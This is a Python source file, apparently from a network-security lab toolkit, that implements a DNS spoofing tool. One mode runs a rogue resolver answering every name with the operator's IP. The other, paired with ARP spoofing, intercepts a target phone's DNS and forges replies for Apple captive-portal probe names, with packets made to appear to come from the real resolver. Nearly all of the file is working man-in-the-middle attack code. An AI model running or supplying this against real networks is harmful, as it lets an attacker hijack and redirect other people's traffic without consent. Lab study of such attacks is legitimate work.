"""Captive-portal DNS responder (Track 3).

Hand-parsed because ``dnslib`` cannot be installed (pypi is blocked). The wire
format is small enough to build with ``struct``:

  header  = txid(2) flags(2) qd(2) an(2) ns(2) ar(2)
  question= qname(labels) qtype(2) qclass(2)
  answer  = 0xC00C ptr qtype(2) qclass(2) ttl(4) rdlen(2) rdata

Two modes:

  A  (own AP / we are the resolver)
       Bind UDP :53 and answer *every* name with our IP.  A -> our IP,
       AAAA -> NODATA (so the client falls back to A instead of stalling).

  B  (in-path on the existing LAN)
       The phone still asks its normal resolver ``R``.  We ARP-spoof ``R`` to
       our MAC (arp_spoof.py) so the queries land on our NIC, sniff them with
       scapy, answer the captive set ourselves and relay every other name to
       the real resolver, preserving the transaction id.  Responses are sent
       at L2 with ``src=R`` so the stub resolver accepts them.

TTL is 1 everywhere so an answer can never outlive a revert.

    python lab/tools/portal/dns_spoof.py --mode A --our-ip 192.168.8.166
    python lab/tools/portal/dns_spoof.py --mode B --iface Ethernet \\
        --phone 192.168.8.108 --resolver 192.168.8.1 --our-ip 192.168.8.166
"""
from __future__ import annotations

import argparse
import pathlib
import socket
import struct
import sys
import threading

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))
import _common as C  # noqa: E402

TTL = 1
TYPE_A = 1
TYPE_AAAA = 28
CLASS_IN = 1

# The names iOS' CaptiveNetworkSupport probes.  Mode B spoofs only these and
# forwards everything else so the phone keeps working normally.
CAPTIVE_NAMES = {
    "captive.apple.com",
    "www.apple.com",
    "apple.com",
    "captive-cdn.apple.com",
}


# ------------------------------------------------------------ wire encoding
def encode_name(name: str) -> bytes:
    out = b""
    for label in name.rstrip(".").split("."):
        if not label:
            continue
        b = label.encode("idna") if _is_idna(label) else label.encode("ascii", "replace")
        out += bytes([len(b)]) + b
    return out + b"\x00"


def _is_idna(label: str) -> bool:
    try:
        label.encode("ascii")
        return False
    except UnicodeEncodeError:
        return True


def decode_name(data: bytes, offset: int) -> tuple[str, int]:
    """Decode a possibly-compressed name; returns (name, next_offset)."""
    labels: list[str] = []
    jumped = False
    end = offset
    seen = set()
    while True:
        if offset >= len(data):
            break
        length = data[offset]
        if length == 0:
            if not jumped:
                end = offset + 1
            break
        if length & 0xC0 == 0xC0:  # compression pointer
            if offset + 1 >= len(data):
                break
            ptr = ((length & 0x3F) << 8) | data[offset + 1]
            if not jumped:
                end = offset + 2
            jumped = True
            if ptr in seen:
                break
            seen.add(ptr)
            offset = ptr
            continue
        offset += 1
        if offset + length > len(data):
            break
        labels.append(data[offset : offset + length].decode("latin-1"))
        offset += length
        if not jumped:
            end = offset
    return ".".join(labels).lower(), end


def parse_query(data: bytes) -> tuple[int, str, int, int] | None:
    """Return (txid, qname, qtype, qclass) or None if malformed."""
    if len(data) < 12:
        return None
    txid, flags, qd, _an, _ns, _ar = struct.unpack("!HHHHHH", data[:12])
    if qd < 1:
        return None
    name, off = decode_name(data, 12)
    if off + 4 > len(data):
        return None
    qtype, qclass = struct.unpack("!HH", data[off : off + 4])
    return txid, name, qtype, qclass


def build_response(
    txid: int,
    qname: str,
    qtype: int,
    qclass: int,
    answer_ip: str | None,
    rcode: int = 0,
) -> bytes:
    """Build a response. A records get `answer_ip`; everything else NODATA."""
    # flags: QR=1 OPCODE=0 AA=0 TC=0 RD=1 (echo) RA=1 RCODE=rcode
    flags = 0x8000 | 0x0100 | 0x0080 | (rcode & 0xF)
    question = encode_name(qname) + struct.pack("!HH", qtype, qclass)

    answer = b""
    ancount = 0
    if qtype == TYPE_A and answer_ip and rcode == 0:
        rdata = socket.inet_aton(answer_ip)
        answer = (
            b"\xC0\x0C"  # pointer to the question name at offset 12
            + struct.pack("!HHIH", TYPE_A, CLASS_IN, TTL, len(rdata))
            + rdata
        )
        ancount = 1
    # AAAA and every other type -> NODATA (ancount 0, NOERROR): the stub
    # resolver falls back to A rather than stalling on an empty AAAA.

    header = struct.pack("!HHHHHH", txid, flags, 1, ancount, 0, 0)
    return header + question + answer


def is_captive(name: str) -> bool:
    name = name.lower().rstrip(".")
    return name in CAPTIVE_NAMES or any(
        name.endswith("." + c) for c in CAPTIVE_NAMES
    )


def log_dns(src: str, name: str, qtype: int, action: str) -> None:
    print(f"[dns] {src:<15} {name} type={qtype} -> {action}", flush=True)


# ------------------------------------------------------------------ Mode A
class DnsUdpServer:
    """Bind UDP :53 and answer every query with our IP (Mode A)."""

    def __init__(self, our_ip: str, host: str = "0.0.0.0", port: int = 53):
        self.our_ip = our_ip
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind((host, port))
        self.sock.settimeout(1.0)
        self._stop = threading.Event()

    def serve_forever(self) -> None:
        print(f"[*] DNS (mode A) on 0.0.0.0:53  answering all -> {self.our_ip}")
        while not self._stop.is_set():
            try:
                data, addr = self.sock.recvfrom(4096)
            except socket.timeout:
                continue
            except OSError:
                break
            q = parse_query(data)
            if not q:
                continue
            txid, name, qtype, qclass = q
            resp = build_response(txid, name, qtype, qclass, self.our_ip)
            try:
                self.sock.sendto(resp, addr)
            except OSError:
                continue
            action = f"A={self.our_ip}" if qtype == TYPE_A else "NODATA"
            log_dns(addr[0], name, qtype, action)

    def stop(self) -> None:
        self._stop.set()
        try:
            self.sock.close()
        except OSError:
            pass


# ------------------------------------------------------------------ Mode B
class DnsInlineSniffer:
    """Intercept the phone's DNS in-path (Mode B) with scapy.

    Captures UDP/53 from the phone, answers the captive set with our IP and
    relays every other query to the real resolver.  All responses leave with
    ``src = resolver`` so the phone's stub accepts them.
    """

    def __init__(
        self,
        iface: str,
        phone_ip: str,
        resolver: str,
        our_ip: str,
        timeout: float = 0.0,
    ):
        try:
            from scapy.all import get_if_hwaddr, conf  # noqa: F401
        except Exception as exc:  # noqa: BLE001
            raise SystemExit(f"scapy required for mode B: {exc}") from exc
        from scapy.all import get_if_hwaddr

        self.iface = iface
        self.phone_ip = phone_ip
        self.resolver = resolver
        self.our_ip = our_ip
        self.our_mac = get_if_hwaddr(iface)
        self.timeout = timeout
        self._stop = threading.Event()
        # one UDP socket used to talk to the real resolver
        self._up = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self._up.settimeout(3.0)

    # -- L2 helpers -------------------------------------------------------
    def _send(self, pkt) -> None:
        from scapy.all import sendp

        sendp(pkt, iface=self.iface, verbose=False)

    def _reply(self, phone_mac: str, sport: int, payload: bytes, src_ip: str) -> None:
        from scapy.all import Ether, IP, UDP, Raw

        pkt = (
            Ether(dst=phone_mac, src=self.our_mac)
            / IP(src=src_ip, dst=self.phone_ip)
            / UDP(sport=53, dport=sport)
            / Raw(load=payload)
        )
        self._send(pkt)

    # -- query handling ---------------------------------------------------
    def _handle(self, pkt) -> None:
        from scapy.all import IP, UDP, Raw

        if not pkt.haslayer(UDP) or not pkt.haslayer(IP):
            return
        udp = pkt[UDP]
        ip = pkt[IP]
        if udp.dport != 53 or ip.src != self.phone_ip:
            return
        if not pkt.haslayer(Raw):
            return
        data = bytes(pkt[Raw].load)
        q = parse_query(data)
        if not q:
            return
        txid, name, qtype, qclass = q
        phone_mac = pkt.src  # Ether.src

        if is_captive(name):
            resp = build_response(txid, name, qtype, qclass, self.our_ip)
            # src = the resolver the phone actually asked
            self._reply(phone_mac, udp.sport, resp, self.resolver)
            log_dns(self.phone_ip, name, qtype, f"CAPTIVE A={self.our_ip}")
            return

        # forward to the real resolver, relay the raw answer back
        try:
            self._up.sendto(data, (self.resolver, 53))
            answer, _ = self._up.recvfrom(4096)
        except (socket.timeout, OSError) as exc:
            log_dns(self.phone_ip, name, qtype, f"forward-failed {exc}")
            return
        self._reply(phone_mac, udp.sport, answer, self.resolver)
        log_dns(self.phone_ip, name, qtype, "relayed")

    def serve_forever(self) -> None:
        from scapy.all import sniff

        bpf = f"udp port 53 and src host {self.phone_ip}"
        print(
            f"[*] DNS (mode B) sniffing {self.iface} [{bpf}]  "
            f"captive -> {self.our_ip}, other -> {self.resolver}"
        )
        stop_filter = lambda _p: self._stop.is_set()  # noqa: E731
        try:
            sniff(
                iface=self.iface,
                filter=bpf,
                prn=self._handle,
                store=False,
                stop_filter=stop_filter,
                timeout=self.timeout if self.timeout else None,
            )
        except Exception as exc:  # noqa: BLE001
            print(f"[!] sniff failed: {type(exc).__name__}: {exc}")

    def stop(self) -> None:
        self._stop.set()
        try:
            self._up.close()
        except OSError:
            pass


def main() -> int:
    C.setup_console()
    ap = argparse.ArgumentParser(description="Captive-portal DNS responder")
    ap.add_argument("--mode", default="A", choices=["A", "B"])
    ap.add_argument("--our-ip", default=C.local_ipv4())
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=53)
    ap.add_argument("--iface", default=None, help="mode B: capture interface")
    ap.add_argument("--phone", default=None, help="mode B: phone IP")
    ap.add_argument("--resolver", default="192.168.8.1", help="mode B: real resolver")
    ap.add_argument("--duration", type=float, default=0.0, help="0 = until Ctrl+C")
    args = ap.parse_args()

    if args.mode == "A":
        srv = DnsUdpServer(args.our_ip, args.host, args.port)
        try:
            srv.serve_forever()
        except KeyboardInterrupt:
            print("\n[*] stopped")
        finally:
            srv.stop()
        return 0

    # Mode B
    if not args.iface or not args.phone:
        print("mode B needs --iface and --phone")
        return 1
    sniffer = DnsInlineSniffer(args.iface, args.phone, args.resolver, args.our_ip,
                               timeout=args.duration)
    try:
        sniffer.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] stopped")
    finally:
        sniffer.stop()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
